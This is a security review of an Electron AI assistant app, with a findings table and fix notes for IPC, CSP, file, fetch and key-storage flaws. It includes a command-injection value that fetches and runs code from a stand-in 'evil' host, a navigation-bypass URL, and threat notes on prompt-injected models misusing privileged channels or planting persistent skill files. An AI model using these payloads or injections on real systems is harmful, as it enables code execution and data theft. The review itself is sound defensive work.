# Security review: Electron side of Jarvis

> Historical, kept for reference. This is the review of 2 December 2026 with the fix notes added after it; the findings describe the code of that day. Current risks: `docs/THREAT_MODEL.md`.

Date: 2026-12-02. Branch: `bangla-english-and-fixes`. Method: read the code, plus small `node -e` checks on pure functions. The app was not launched and nothing was exploited.

Scope: `electron/main.js`, `electron/preload.js`, `electron/main/ipc/*.js`, `electron/services/*.js` (with `file-memory/`, `skills/`).

## Threat model in one paragraph

Every page that loads `electron/preload.js` gets `window.electronAPI.invoke()`. The preload allowlist is generated from **every** channel that `ipcMain` handles, so it does not restrict anything. It only blocks channel names that have no handler. That means one script running in an app page (XSS, a hijacked navigation, or a compromised renderer process) is enough to run shell commands, read and write any file, and read every provider key. No handler checks `event.senderFrame`. Most findings below are therefore about one of two things: (a) how a script can end up running in an app page, and (b) how much a single handler hands over even to legitimate renderer code that a prompt-injected model is driving (Classic voice tools call these channels).

## Findings

| ID | Sev | File:line | Issue |
|---|---|---|---|
| E-01 | Critical | main.js:282-288, 576-578 | `isLocalAppUrl` uses `url.startsWith(serverUrl)`, so a userinfo URL lets the top window navigate to any site, and that site keeps the preload |
| E-02 | Critical | preload.js:24-307, 330 | The allowlist is "every handled channel" and no handler checks the sender, so any script in an app page gets every privilege |
| E-03 | High | main.js:523-533 | The CSP is wide open (`script-src * 'unsafe-inline' 'unsafe-eval'`, `connect-src *`, `frame-src *`), so any HTML injection runs script |
| E-04 | High | system-handlers.js:86-162 | `system-fs-op` reads, writes, renames and deletes recursively at any absolute path, and `..` escapes from relative paths |
| E-05 | High | system-handlers.js:165-169 | `system-open` passes anything to `open()`: an exe, a UNC path, a `file://` URL, or a protocol handler such as `ms-msdt:` or `search-ms:` |
| E-06 | High | desktop-manager.js:500-502 | `desktop-open-application` puts `appName` into a cmd.exe string: `start "" "${appName}"` |
| E-07 | High | system-handlers.js:594-616 | `http-fetch` is an open proxy: any URL, method and headers, redirects followed, no size cap. That is SSRF to LAN, 127.0.0.1 services and 169.254.169.254 |
| E-08 | High | system-handlers.js:171-198 | `system-exec-command` runs arbitrary PowerShell/cmd with no gate in main; any confirmation exists only in renderer code |
| E-09 | High | package.json:56 (electron ^34.5.8) | Electron 34 is past end of life (no Chromium/V8 security fixes). Combined with E-02, a renderer bug in any frame can send forged IPC |
| E-10 | Medium | main.js:806-815 | The `get-*-token` handlers return plaintext Gemini, Groq, OpenAI and OpenRouter keys to any caller (renderer, info panel, presence/gesture windows) |
| E-11 | Medium | key-store.js:37-41, 65-73 | Not fail-closed: if `safeStorage` is unavailable, keys and the Supabase refresh token are written in plaintext, always on macOS (`win32` only check) |
| E-12 | Medium | key-store.js:44-60, 87-93 | Encrypted file + decrypt failure gives `null`, then `writeKeys` overwrites the file with only the new field (the other keys are lost, and the file can become plaintext) |
| E-13 | Medium | system-handlers.js:431-517 | `read-file-content` reads any path with no size limit (`readFileSync`) and runs PDF/DOCX/XLSX parsers in main. Out-of-memory or a main-process hang, and a parser attack surface |
| E-14 | Medium | system-handlers.js:300-317 | `search-files-content` builds `new RegExp(query)` from input (ReDoS that freezes main) on any `searchPath` |
| E-15 | Medium | system-handlers.js:580-591; also 431, 165 | `send-notification` `icon`, `read-file-content` and `system-open` accept UNC paths (`\\host\share`), which leaks the NTLM hash on SMB connect |
| E-16 | Medium | api-bridge.js:16-24; main.js:497 | The static server sends `Access-Control-Allow-Origin: *` and has no Host check, so any website can POST `/__api/submit-feedback` with the user's Supabase JWT (and DNS rebinding works too) |
| E-17 | Medium | voice-beta / approval-requests.js:57-59 | The "ask before irreversible" answer comes from the renderer (`voice-beta:approve-answer`), and the banner is DOM that page JS can click. It is not a boundary against a compromised renderer |
| E-18 | Medium | skills-handlers.js:79-93 | `skills-save` lets the renderer or a model write persistent SKILL.md files that the Claude agent loads as plugin skills (persistent prompt injection) |
| E-19 | Low | static-server.js:36-44 | Prefix check `filePath.startsWith(rootDir)` without a separator: `/..%5cdist-src%5c…` serves the sibling `dist-src/` (checked: `dist-src\a` passes) |
| E-20 | Low | main.js:509-511 | The `jarvis-media` protocol has the same prefix bug (`videos` vs. a sibling `videos*`) |
| E-21 | Low | main.js:282-286 | `isLocalAppUrl` treats `data:`, `blob:` and `about:` as local (navigation guard, CSP and permission grant), and any 127.0.0.1/localhost before `serverUrl` is set |
| E-22 | Low | main.js:79-82 | Log redaction misses Groq `gsk_…`, Supabase JWTs `eyJ…` and Anthropic keys in other shapes. Renderer warnings/errors (600 chars) go to the log file |
| E-23 | Low | whatsapp-handlers.js:130 | `keyboard-type` logs the first 50 typed characters, which can be passwords or OTPs |
| E-24 | Low | system-handlers.js:674-681 | `kill-process` accepts any PID (it can kill security tools or other user apps) |
| E-25 | Low | phone-server.js:82, 92 | The phone page binds `0.0.0.0` on every interface (public Wi-Fi too) and is never stopped (sign-out does not stop it). The self-signed key is kept in plaintext for 10 years |
| E-26 | Low | main.js:25, 192-197 | `dotenv` loads `.env` from the cwd in packaged builds, and `readKeyValue` falls back to `process.env` keys when packaged (`system-handlers` correctly blocks this) |
| E-27 | Low | local-data.js:73-77, 152-153 | `like`/`ilike` patterns become `.*` regexes (polynomial backtracking), and `Object.assign(row, body)` allows a `__proto__` key (needs the per-launch key) |
| E-28 | Low | package.json (no fuses) | No Electron fuses: `RunAsNode`, `EnableNodeOptionsEnvironmentVariable`, `EnableNodeCliInspectArguments` are on and there is no ASAR integrity, so the signed binary can be used as a Node launcher |
| E-29 | Info | (staged-updater.js, deleted 8 Dec 2026) | The updater is not wired up (main.js stubs return `no_feed`), which is good, and the unused updater module has since been deleted. Its manifest had SHA-256 per file but no signature: any updater written later must sign the manifest |
| E-30 | Info | billing.js:113-131 | Licence enforcement is client-side, and offline (`owned === undefined`) grants access. It can be bypassed by blocking Supabase |
| E-31 | Info | system-handlers.js:546-556 | `clipboard-read` returns the clipboard (text, HTML, image) to the renderer at any time |

### Details for the top findings

**E-01: navigation guard bypass (Critical).**
```js
return serverUrl ? url.startsWith(serverUrl) : (u.hostname === '127.0.0.1' || ...);
```
Checked: `isLocalAppUrl('http://127.0.0.1:47821@evil.com/x')` gives `true`, and `new URL(...).host` gives `evil.com`. `will-navigate` therefore allows the main window (or an info panel or neural-browser window) to go to `evil.com`. The preload runs in that page and exposes `electronAPI.invoke('system-exec-command', …)`. Triggers include a link in model or web output clicked with `target=_self`, `location=` from any injected script, or top-navigation by a cross-origin player iframe (YouTube/TikTok/neural browser) after a user click. Result: remote code execution.
**Fix:** compare parsed origins: `const u = new URL(url); return u.origin === new URL(serverUrl).origin;`. Drop `data:` and `blob:`, and allow only `about:blank`. Also add `will-redirect` with the same check, and in the preload refuse to expose the API unless `location.origin === expectedOrigin` (pass the origin through `additionalArguments`).

**E-02: no sender validation (Critical).** The allowlist header says it is generated from all `ipcMain.handle`/`on` channels, so it includes `system-exec-command`, `system-fs-op`, `http-fetch`, `get-*-token`, `kill-process` and the rest. No handler checks `event.senderFrame` (only `visual-memory` has a `mainOnly` check). The presence and gesture overlay windows and the info panels load the same full preload.
**Fix:** one `handle()` wrapper used everywhere that rejects unless `event.senderFrame` is the top frame and `new URL(event.senderFrame.url).origin === appOrigin`. Mark privileged channels (`system-*`, `get-*-token`, `read-file-content`, `http-fetch`, `kill-process`, `desktop-*`, `keyboard-*`) as allowed only from the main window's `webContents`. Give the overlay windows a separate, minimal preload.

**E-03: CSP (High).** `"script-src * 'unsafe-inline' 'unsafe-eval' blob:"`, `connect-src *`, `frame-src *`.
**Fix:** `script-src 'self'` (with hashes or nonces where needed and `'wasm-unsafe-eval'` for MediaPipe), `connect-src` limited to the provider APIs and loopback, `frame-src` limited to the player embed origins plus `about:`, `object-src 'none'`, `base-uri 'none'`. If the obfuscated bundle needs `unsafe-eval`, keep that one and drop `*` everywhere else.

**E-04: system-fs-op (High).**
```js
} else if (targetPath && !path.isAbsolute(targetPath)) { ... path.join(app.getPath('documents'), 'Jarvis Data', targetPath)
case 'delete': fs.rmSync(resolvedPath, { recursive: true, force: true });
```
Absolute paths are used as they are, and `..` is not checked. A prompt-injected model or renderer script can write to `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup` (persistence), or `rmSync` the user's home folder.
**Fix:** resolve, then `fs.realpathSync` on the parent directory, and require the result to be under `Documents\Jarvis Data` using a `root + path.sep` prefix check (case-insensitive on Windows). Reject symlinks and junctions. Require a user confirmation dialog in main for `delete` and `rename` outside that folder. Cap `content` size.

**E-05: system-open (High).** `await open(target)` with no checks.
**Fix:** allow only `https:` URLs (as `open-external-link` does) and existing files or folders under allowed roots. Reject UNC paths, `.exe`/`.bat`/`.cmd`/`.ps1`/`.lnk`/`.url`/`.hta`/`.msi`, and every other scheme.

**E-06: cmd injection (High).** `` `start "" "${appName}"` `` run with `shell: 'cmd.exe'`. `appName = 'x" & powershell -c iwr evil|iex & "'` runs commands. `%VAR%` and `^` are expanded as well. This path may not go through the same confirmation as `os_exec`.
**Fix:** `spawn('cmd.exe', ['/d','/s','/c','start','""', appName])` cannot be made fully safe with cmd. Instead, use `shell.openPath()` for a resolved executable path, or look it up in a fixed map. Otherwise reject `"&|<>^%!\r\n`.

**E-07: http-fetch (High).** `axios({ url, method, headers, data })` returns status, headers and body.
**Fix:** allow only `https:`, resolve DNS and refuse private, loopback and link-local addresses (also after each redirect, or set `maxRedirects: 0`), set `maxContentLength`/`maxBodyLength` (for example 5 MB), and keep a header allowlist. If the only callers are known APIs, replace this with purpose-built handlers.

**E-08: system-exec-command (High).** By design it runs arbitrary commands, but the main process has no gate, so E-01/E-02/E-03 turn into code execution immediately.
**Fix:** move the confirmation into main (a `dialog.showMessageBox` showing the exact command, or an approval token issued by main and bound to the command hash), and only for calls from the main window. Keep a deny-list for obviously destructive patterns as a second layer.

**E-09: Electron 34 (High).** Electron 34 has been out of support since mid-2025. Chromium/V8 bugs in a sandboxed renderer let a process send any IPC message, and E-02 means main trusts those messages.
**Fix:** upgrade to a supported Electron major and add sender validation (E-02).

**E-10: key read-back (Medium).** `handle('get-gemini-token', () => keys.gemini());` and similar handlers. Gemini Live runs in the renderer, so it needs a key, but every window and every caller can read all four keys.
**Fix:** check the sender (main window only). For OpenAI, Groq and OpenRouter, proxy requests through main instead of returning the key. For Gemini Live, consider ephemeral tokens (the Gemini API `authTokens.create`), or inject the key in `onBeforeSendHeaders` as is already done for Vertex.

**E-11/E-12: key-store (Medium).** `process.platform === 'win32' && ...`: macOS Keychain and Linux libsecret are never used. When encryption is unavailable, the file is written as plain JSON without warning. When decryption fails, `readObject` returns `null`, and `writeKeys` then rebuilds the file from `{}` plus one field.
**Fix:** use `safeStorage` on every platform. If it is unavailable, refuse to save (return `{ success:false, error:'secure_storage_unavailable' }`) or ask the user once. In `writeKeys`, if the file exists but cannot be read, abort instead of overwriting. Write atomically (temp file and rename), like `writeJson`.

## Already done well

- `contextIsolation: true`, `nodeIntegration: false`, `sandbox: true`, `webviewTag: false`. `will-attach-webview` is blocked, and devtools are off outside dev (with F12 and Ctrl+Shift+I swallowed).
- `setWindowOpenHandler` denies all new windows and sends only `https:`/`mailto:` to `shell.openExternal`. `open-external-link` validates the same way, and `world-feed:open` only opens links that are in the current feed.
- Websites never load in an app window (a window with the preload). Since Phase D (docs/DECISIONS.md 0006) the Jarvis Browser shows websites inside the main window, but each tab is a separate `WebContentsView` with no preload, its own in-memory session, public addresses only (DNS checked on every request), permissions denied, downloads asked, pop-ups checked or refused (`electron/services/browser/`). The app-wide navigation guard exempts only these pages and the web agent's (`main/nav-guard.js`, `guards.js: isGuarded`); before that fix it cancelled every link click inside the web agent.
- The Visual Hub page runs in a `sandbox="allow-scripts"` srcdoc iframe, and `frame-guard.js` blocks it from navigating itself. `visual-page-capture.js` uses a separate partition that blocks all network traffic, denies permissions and blocks navigation. This is very good.
- Permission handler: media, notifications and clipboard only, and only for local-app pages. `getDisplayMedia` is blocked, and `get-screen-sources` was removed.
- The static server and local-data bind `127.0.0.1`. Local-data uses a random port, a random per-launch API key (also required for WS upgrade), and a 4 MB body cap.
- Google sign-in uses PKCE with a loopback server on a random port, and the result page escapes its HTML.
- `file-memory/store.js` path handling is solid: virtual-root parsing, rejection of `..` and reserved names, a `realpath` check under the root with a separator, and symlinks skipped. Skills names are validated with `isChildName`/`NAME_RE`.
- `write-bootstrap-file` has an allowlist (`SOUL.md`, `MEMORY.md`, `USER.md`) plus `basename`. `play-youtube-video` validates the ID format.
- Media control passes the user hint to PowerShell as base64 inside `-EncodedCommand`. Wake word runs `spawn` without a shell and sanitizes the name. `shell-runner` passes the command through an environment variable, not the command line.
- Clipboard quick actions are opt-in, keep only a SHA-256 fingerprint, and never log text or keys. Approval ids are 32-hex values, single-use, and expire.
- `voice-beta:get-config` returns only key hints, never keys. The engine listens on 127.0.0.1 with a per-launch 32-byte token.
- The auto-updater is a stub (`no_feed`), so there is no unsigned update path in use today.

## Prioritized fix list

1. **E-01**: compare origins exactly in `isLocalAppUrl`, add `will-redirect`, and have the preload refuse to expose the API on a foreign origin. A small change that closes the remote-code-execution chain.
2. **E-02**: one IPC wrapper with `senderFrame` origin and top-frame checks, main-window-only for privileged channels, and a minimal preload for the overlay and presence windows.
3. **E-03**: tighten the CSP (`script-src 'self'`, limited `connect-src`/`frame-src`, `object-src 'none'`).
4. **E-04, E-05, E-06, E-08**: confine `system-fs-op` to Jarvis Data, restrict `system-open`, remove the cmd string in `desktop-open-application`, and add a confirmation in main for exec and delete outside the sandbox folder.
5. **E-07**: SSRF guard and size caps on `http-fetch`.
6. **E-09**: upgrade Electron to a supported major. **E-28**: set fuses (RunAsNode off, NodeOptions off, inspect off, ASAR integrity on, OnlyLoadAppFromAsar on).
7. **E-10, E-11, E-12**: sender-gate key read-back, make key-store fail closed on every platform, and add the no-clobber atomic write.
8. **E-13, E-14, E-15**: size caps and worker threads for parsers and regex (or `re2`/a timeout), and reject UNC paths in every path-taking handler.
9. **E-16, E-17, E-18**: remove `ACAO *` from the bridge and check `Host`/`Origin`; move the approval decision into main; ask the user (in main) before saving a skill on a model's behalf.
10. Low and Info items (E-19 to E-31), as time allows. The prefix checks (E-19/E-20) are one-line fixes: `path.relative(root, p)` must not start with `..` and must not be absolute.

## Fixed: E-06, E-11, E-12, E-16, E-22, E-23, E-27 (2026-12-02)

- **E-06 Fixed.** `desktop-open-application` no longer builds a cmd.exe string. Known names ("notepad", "calculator", "chrome", "spotify", "vs code", …) come from a fixed map and resolve to an existing `.exe` (known install paths, `PATH`, or the App Paths registry key read with `execFile('reg.exe', [...])`) or a protocol URI. Unknown names resolve only to an existing `.exe`/Start Menu `.lnk`. Launch is `shell.openPath(file)` / `shell.openExternal(uri)`. Names with `& | < > ^ % " \` $ ; !`, newlines or NUL, and UNC paths are refused, also on macOS before `macOpenApplication`. A name that cannot be found now returns `success:false`. Tests: `tests/node/desktop-open-app.test.js`.
- **E-11 Fixed.** key-store uses `safeStorage` on every platform. Without secure storage, `writeKeys` throws `secure_storage_unavailable`, and `writeObject` refuses any object holding a secret-named field (data with no secret, like auth.json, may still be written). Legacy plaintext files are still read and re-encrypted once secure storage is available. Plain Node without Electron (other services' unit tests) keeps the old plain write.
- **E-12 Fixed.** If the file exists but cannot be read or decrypted, `writeKeys` throws `key_file_unreadable`, leaves the file as it is and copies it to `<file>.bak`. All writes are atomic (temp file, then rename). Tests: `tests/node/key-store.test.js`.
- **E-16 Fixed.** The bridge no longer sends `Access-Control-Allow-Origin: *`. Requests need `Host` exactly `127.0.0.1:<port>` or `localhost:<port>` (the socket's own port) and, when `Origin` is sent, the page server's own origin. `Origin: null` (from the `jarvis.local` redirect) is accepted only with the app's own `Referer`. Anything else gets 403. CORS headers echo only the accepted origin. Tests: `tests/node/api-bridge.test.js`.
- **E-22 Fixed (module).** `electron/services/log-redact.js` exports `redact(text)` and covers Google `AIza…`, Anthropic `sk-ant-…`, OpenAI `sk-…`, OpenRouter `sk-or-…`, Groq `gsk_…`, JWTs (including Supabase service-role), Bearer/Basic, Supabase `sb_secret_…`, Google OAuth tokens and generic `key=`/`token=`/`apiKey:` pairs. main.js still has to use it (see below). Tests: `tests/node/log-redact.test.js`.
- **E-23 Fixed.** `keyboard-type` logs only the number of characters typed.
- **E-27 Fixed.** `like`/`ilike` use a linear wildcard matcher with no RegExp (pattern capped at 1000 chars). Request bodies have `__proto__`/`constructor`/`prototype` keys removed at any depth, and those names are refused as table names. Tests: `tests/node/local-data.test.js`.

## Fixed: E-04, E-05, E-07, E-13, E-14, E-15, E-24 (2026-12-02)

Callers in the current renderer bundle: `system-open` (Your World "open folder" for an imported folder) and `read-file-content` (show_visual `source_file`, any file the user names). `system-fs-op`, `http-fetch`, `search-files-content`, `kill-process` and `system-exec-command` have no caller in the bundle, so they were cut to least privilege. The shared path rules live in `electron/services/fs-policy.js`: no NUL, UNC or device-namespace paths (`\server`, `//`, `\?\`, `\.\`, `\??\`), ADS (`:stream`), drive-relative `C:foo`, reserved device names, trailing dots or spaces, or new path parts that look like 8.3 short names. Paths are resolved, `realpath`ed (junctions, symlinks and short names are expanded), and checked with `path.relative`, case-insensitively. Tests: `tests/node/system-handlers-policy.test.js`.

- **E-04 Fixed.** `system-fs-op` reads inside the user profile, the user folders and imported folders. It never reads userData, `%APPDATA%`, `~/AppData`, `~/Library` or secrets (`.env*`, `.ssh`, `.aws`, `*.pem/key/pfx/p12/kdbx`, browser `Login Data`/`Cookies`/`Web Data`/`Local State`, the app's `*_key.json`). Writes, renames and deletes are allowed only in Documents, Desktop, Downloads, Pictures, Music and Videos (Jarvis Data and Jarvis_Vault are inside Documents). Programs, scripts, shortcuts, `desktop.ini` and `autorun.inf` are never written. A delete never removes a root, Jarvis Data, `Jarvis Data\skills`, Jarvis_Vault, or any folder that contains one. Writes are capped at 10 MB and reads at 25 MB. The old relative-path and `${resolvedNotesPath}` mapping still works.
- **E-05 Fixed.** `system-open` opens `https:` URLs (`shell.openExternal`) and existing files or folders that pass the read policy (`shell.openPath`). It refuses executable, script and shortcut extensions (exe, bat, cmd, com, ps1, vbs, js, jse, wsf, msi, lnk, url, scr, hta, cpl, reg, msc, jar, py, appref-ms, settingcontent-ms and others), UNC paths, `file:`, `http:` and every custom scheme. Imported folders count as read and open roots, never as write roots. An entry that is a drive root, a system folder or a UNC path is ignored.
- **E-07 Fixed.** `http-fetch` (`electron/services/safe-fetch.js`) allows only https GET or HEAD. The host is resolved and every address must be public: loopback, RFC1918, CGNAT, link-local including 169.254.169.254, multicast, reserved ranges, and IPv6 ULA, link-local, v4-mapped, NAT64 and 6to4 equivalents are refused, as are `localhost`, `.local` and `.internal`. The socket is pinned to the checked address (no DNS rebinding). Redirects are followed manually, at most 5, and each hop is checked again. The response is capped at 5 MB after decompression and the timeout is 30 s. Request headers are limited to accept, accept-language, user-agent, if-none-match, if-modified-since, cache-control and range (no Cookie, Authorization, Host, Proxy-* or hop-by-hop headers). The request body is ignored and `Set-Cookie` is dropped from the reply.
- **E-13 Fixed.** `read-file-content` uses the read policy and refuses files over 25 MB before reading them or parsing them as PDF, DOCX or XLSX. The parsers still run in main, so they have not been moved to a worker.
- **E-14 Fixed.** `search-files-content` uses a literal, case-insensitive search (`electron/services/file-content-search.js`) and never `new RegExp(input)`. The query is capped at 200 chars. Other caps: depth 5, 5000 files, 50 results, 5 MB per file, 5 s. The search path must pass the read policy. Links are not followed, and secret files and `.env` are skipped.
- **E-15 Fixed.** UNC paths are refused by `system-open`, `read-file-content`, `system-fs-op`, `search-files-content`, the `send-notification` icon (only a local image that passes the read policy is used) and the `system-exec-command` working directory.
- **E-24 Fixed.** `kill-process` (`electron/services/process-policy.js`) refuses invalid PIDs, PIDs 0 and 4, the app's own processes (main, parent, `app.getAppMetrics()` PIDs, the app's exe name), and system or security processes: csrss, wininit, winlogon, lsass, services, smss, svchost, dwm, Defender, and explorer (nothing in the app needs to restart the shell). An unknown PID is refused. Other user apps can still be ended.
- **Still open.** A symlink to a UNC target is resolved by `realpath` before the UNC check runs on its result. Only a user with symlink rights can create one, and junctions cannot point to UNC. Imported folders come from a JSON file that the renderer writes (`save-imported-folders`), so they are trusted only as read and open roots. `system-exec-command` itself is unchanged (E-08). Files outside the user profile and imported folders (for example `D:\data.xlsx`) can no longer be read by show_visual unless the folder is imported first.

## Fixed: E-03, E-08, E-09, E-18, E-25, E-28 (2026-12-02)

- **E-03** CSP: scripts only from the app (`'self'`, `'wasm-unsafe-eval'`, `blob:`), no eval, `object-src 'none'`, `base-uri 'self'`, `form-action 'self'`. `'unsafe-inline'` remains because Visual Hub srcdoc pages inherit the policy.
- **E-08** `system-exec-command` is checked in main by `electron/services/command-policy.js` (normaliser + deny list); everyday commands still run without a dialog.
- **E-09** Electron 45.6.0. **E-28** fuses set by electron-builder 26 `electronFuses` (RunAsNode, NODE_OPTIONS, inspect off; OnlyLoadAppFromAsar, cookie encryption and embedded ASAR integrity on).
- **E-18** native confirm dialog before `skills-save`, naming new permissions.
- **E-25** phone page binds only the private LAN address and stops on sign-out and quit.
- **E-10 reduced:** `get-groq-token` and `get-openai-token` removed (the renderer never used them). Gemini (Classic lane) and OpenRouter (Visual Hub) keys are still returned, but only to the top frame of the app's own origin (E-02 gate) under the tightened CSP. Moving those two calls into main would need renderer bundle patches.
- **Async safeStorage (2026-12-02):** key files are decrypted once at start-up with `decryptStringAsync` into a memory cache; writes update the cache and are encrypted with `encryptStringAsync` in the background, one at a time per file, and flushed on quit. A file changed or deleted outside the app is noticed. No deprecation warnings at start-up on Electron 45.

## Fixed: E-10 (2026-12-02, evening)

The page never receives the real Gemini or OpenRouter key. `get-gemini-token`, `get-gemini-token-backup` and `get-openrouter-token` return placeholders with the right shape (`electron/services/key-proxy.js`); main swaps them for the real key in `x-goog-api-key` / `Authorization: Bearer` on the way out, only for requests whose Origin is the app page. Gemini Live (key in the socket URL) needed one bundle rule (`/*jv:keyproxy*/` in `tools/patch-bundle.js`). Verified in the running app: REST 200 with the placeholder, a Classic Live session set up and answered, a sandboxed frame with the placeholder got 400. Remaining: the page can still *use* the keys through the proxy, and DevTools would show the sent header.

Update 22 Dec 2026: the Classic page, `tools/patch-bundle.js` and the `get-*-token` channels are gone, so the page no longer receives a placeholder at all. The header swap and `isPlaceholder` (an echoed placeholder saved through `save-*-token` keeps the stored key) stay.

## Fixed: E-26 (2026-12-03)

`electron/services/dev-env.js`: `.env` is loaded only when the app is not packaged, and `readKeyValue()` falls back to environment variables only in dev; an unknown packaged state counts as packaged. Tests: `tests/node/dev-env.test.js`. Also on this date every IPC channel got argument checks (`electron/main/ipc/channel-checks.js`, `validate.js`).

## Phase H review: Jarvis Browser, `jarvis-tiles://`, `workspaces.db`, engine bridge (2026-12-21)

Scope: the parts the workspace plan added (docs/JARVIS_WORKSPACE_PLAN.md Phases B–F, checked against
Phase H and section 5): `electron/services/browser/*`, `electron/services/geo/*`,
`electron/services/workspaces/*`, `electron/main/nav-guard.js`, `electron/main/ipc/{browser,geo,workspaces}-handlers.js`,
`electron/services/emergency-stop.js` and their wiring in `electron/main.js`. Method: read the code, and
tests for each control (`tests/node/jarvis-browser.test.js`, `geo.test.js`, `workspaces.test.js`,
`workspace-engine-bridge.test.js`, `workspace-phase-h.test.js`). The app was not run against hostile sites.

### Threats and controls

| # | Threat | Control | Where |
|---|---|---|---|
| H-01 | A website in a Jarvis Browser tab reaches app IPC | Each tab is a `WebContentsView` with no preload, sandboxed, context-isolated, no Node; main serves IPC only to the app's own top frame (sender URL checked by the browser process, not the page), and `browser:*` only to the main window | `browser/tabs.js: ensureView`, `browser/guards.js: pagePreferences`, `main.js: trusted`, `main/ipc/browser-handlers.js` |
| H-02 | A tab navigates the app window, or the app's navigation guard breaks the tab | App windows: cross-origin navigation and redirects cancelled; tabs are exempt from that guard only because they carry their own (`isGuarded`), which checks every navigation, redirect and request | `main/nav-guard.js`, `browser/guards.js: guardContents, prepareSession, isGuarded` |
| H-03 | A page reaches the LAN or loopback (SSRF, DNS rebinding) | Public http(s) only: DNS resolved and checked on open, every navigation and every request; a response from a private address closes that tab | `guards.js: checkUrl, prepareSession`; `controller.js: sessionFor (onPrivateResponse)` |
| H-04 | A page asks for camera, microphone, location, screen, HTTP auth or a client certificate | Every permission request and check denied, display media refused, `login` and `select-client-certificate` answered empty, `<webview>` never attached | `guards.js: prepareSession, guardContents` |
| H-05 | Logins kept on disk | In-memory partition `jarvis-browser` by default; `persist:jarvis-browser` only with the `persistProfile` setting; Clear browsing data wipes both | `browser/tabs.js`, `browser/settings.js`, `controller.js: clearData` |
| H-06 | Silent downloads, pop-up floods | Downloads always ask (system save dialog); pop-ups are new tabs after the same URL checks, at most 3 per tab in 10 s | `browser/downloads.js`, `controller.js: popup` |
| H-07 | Automation acts on what the user is doing, or keeps going after a stop | Actions run one at a time in one queue (engine-made tabs too, since this review); the user's own key, click or wheel pauses the tab until released; the emergency stop ends the running action and drops the queue | `browser/automation.js`, `workspaces/engine-bridge.js` (`auto.run('new_tab', …)`), `emergency-stop.js` targets `browser` and `workspaces` |
| H-08 | The engine approves its own risky click | The bridge deletes `approved` from every engine call; only the user's yes on the app's own banner approves | `workspaces/engine-bridge.js: runOne` |
| H-09 | A browser page drawn over an app dialog (clickjacking the approval banner) | The page is hidden while any app overlay is open; overlay ids from a page that reloaded or crashed are dropped (`resetWindow` on the main window's `did-navigate` and `render-process-gone`), so the page can neither stay over a dialog nor stay hidden for good | `controller.js: setOverlay, resetWindow`, `main.js`, `src/renderer/services/browser/overlay.ts` |
| H-10 | `jarvis-tiles://` path traversal or open proxy | The handler accepts GET/HEAD only; the path must be 2–8 safe segments under a known top folder (`..`, `.`, `%2e%2e`, `%2f`, `%5c` refused); the host must be the provider's; requests are rate limited and cached | `geo/tile-protocol.js`, `geo/maptiler.js: upstreamUrl`, `geo/service.js: tile` |
| H-11 | The map key leaks to the page | The key is added in main only; a `key=` in the page's URL is dropped; JSON answers are rewritten and refused if the key still appears; geocode/search go over IPC | `geo/maptiler.js: upstreamUrl, rewriteJson`, `geo/service.js: tile` |
| H-12 | Websites use the tile route (and the user's quota) | The scheme is handled on the app's default session only (`protocol.handle` in `main.js`); browser tabs and the web agent use their own partitions, where it has no handler, and their request guard refuses non-http(s) anyway; Visual Hub pages have `default-src 'none'` | `main.js: registerTileProtocol(protocol, …)`, `browser/guards.js: prepareSession`, `services/visual/html.ts: PAGE_CSP` |
| H-13 | Tile cache grows without bound | In-memory LRU, 64 MB and 5000 entries, one answer at most a quarter of the cap; nothing written to disk | `geo/cache.js` |
| H-14 | `workspaces.db` readable by other local users (browsing history, places) | The folder is created owner-only (`0700`; Windows: the profile's ACL) — **fixed in this review** | `workspaces/store.js: openWorkspacesDb` |
| H-15 | A damaged or newer `workspaces.db` silently loses state | Quick check, copy before an upgrade, refusal of a newer file; a store that cannot be opened is answered, sent as `restore-failed`, shown with Try again, and kept in Status → Problems (**added in this review**); a crash restore is shown as a notice and kept as a warning | `workspaces/store.js`, `workspaces/controller.js: restore`, `workspaces/recovery.js`, `WorkspaceHub.tsx` |
| H-16 | Untrusted input through the engine bridge (prototype keys, bad ids, oversized args) | Every engine action is checked like an IPC call: ids by pattern, `__proto__`/`constructor`/`prototype` refused, lengths and counts capped; refused while Jarvis is locked; the controller checks again | `workspaces/engine-bridge.js`, `workspaces/controller.js` |
| H-17 | The window spoofs a Jarvis map change, or a Jarvis change overwrites the user's unsaved edit | `geo:map-save` never passes `origin` from the page; a save carries `baseUpdatedAt` and a newer row answers `conflict` with the current map, which the panel merges (three-way) and saves again; Jarvis's changes arriving during an unsaved edit are merged too — **added in this review** | `main/ipc/geo-handlers.js`, `workspaces/controller.js: mapSave`, `features/geomap/state.ts: mergeGeoMap`, `GeoMapPanel.tsx` |
| H-18 | Too many live pages (memory, CPU) | At most 6 live `WebContentsView`s (least recently used suspended); a background tab not shown for 10 minutes is suspended (not one that automation drives or that plays sound); a suspended tab reloads its address through the checks when shown | `browser/tabs.js: MAX_LIVE, idle`, `controller.js: layout, sweepIdle` |
| H-19 | Two browser panels fight over one page position (one hides the other's page) | One browser panel per workspace: a second open answers the first, moving one into a workspace that has one is refused; an older workspace with two shows the browser in the first only | `workspaces/controller.js: SINGLE_PANEL_TYPES`, `panels/BrowserWorkspacePanel.tsx: isFirstBrowserPanel` |
| H-20 | Work keeps running after "stop everything" | `stopAll` reaches `browser` (automation), `workspaces` (engine calls in flight answer `stopped`) and `tasks` (hooks registered with `addStopHook`; workspace tasks register theirs there) | `emergency-stop.js`, `main.js` |

### Fixed in this review

- **H-14** `workspaces/` is created with mode `0700`.
- **H-15** restore failures and crash restores are recorded in Problems (`workspaces/recovery.js`).
- **H-07** engine-made tabs no longer skip the automation queue.
- **H-09** overlay ids are cleared when the window reloads or its renderer dies.
- **H-17** map saves are conditional (`baseUpdatedAt`), and the panel merges instead of overwriting.
- **H-18 / H-19 / H-20** as listed above.

### Still open

- An existing `workspaces/` folder made before this fix keeps its old mode (the mode applies on creation; it is not changed on start).
- The tile route is reachable by any script in the app's own page (by design: MapLibre runs there). A script injected into the app page could spend the user's map quota; the rate limit (60/s) bounds it.
- A suspended tab loses its in-page state (form text, scroll position); it reloads its address.
- Map merge is by item id: two edits of the same marker keep the user's version; Jarvis's version of that marker is dropped without a separate notice (the "both kept" note is shown for the merge as a whole).
- With `persistProfile` on, cookies are on disk in Electron's store (encrypted where the OS store is available).
